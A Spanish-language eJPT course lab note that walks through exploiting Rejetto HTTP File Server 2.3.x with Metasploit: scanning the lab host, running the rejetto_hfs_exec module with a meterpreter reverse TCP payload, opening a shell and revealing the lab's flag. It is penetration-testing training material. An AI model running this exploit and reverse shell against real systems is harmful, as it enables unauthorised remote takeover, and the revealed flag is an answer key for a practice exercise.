---
title: "HFS - Explotación con MSF"
aliases:
  - "HFS - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 HFS - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Windows: HTTP File Server](https://attackdefense.com/challengedetails?cid=1945)
> - IP objetivo: `10.2.19.226`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [Rejetto HTTP File Server (HFS) 2.3.x - Remote Command Execution](https://www.exploit-db.com/exploits/39161)

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.19.226
setg RHOST 10.2.19.226
workspace -a HFS
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sS -sV -O 10.2.19.226
```

![db_nmap -sS -sV -O 10.2.19.226](assets/image-20230416104826584.png)

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
info
# Description:
#   Rejetto HttpFileServer (HFS) is vulnerable to remote command 
#   execution attack due to a poor regex in the file ParserLib.pas. This 
#   module exploits the HFS scripting commands by using '%00' to bypass 
#   the filtering. This module has been tested successfully on HFS 2.3b 
#   over Windows XP SP3, Windows 7 SP1 and Windows 8.
run
```

```bash
# Type of payload can be changed base on the target O.S. architecture
set payload windows/x64/meterpreter/reverse_tcp

# Always check for the LHOST and LPORT values
run
```

```bash
shell
cd /
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `f74c8347798f4082daf4b4570dba094a`
>
> ![](assets/image-20230416110124037.png)

------
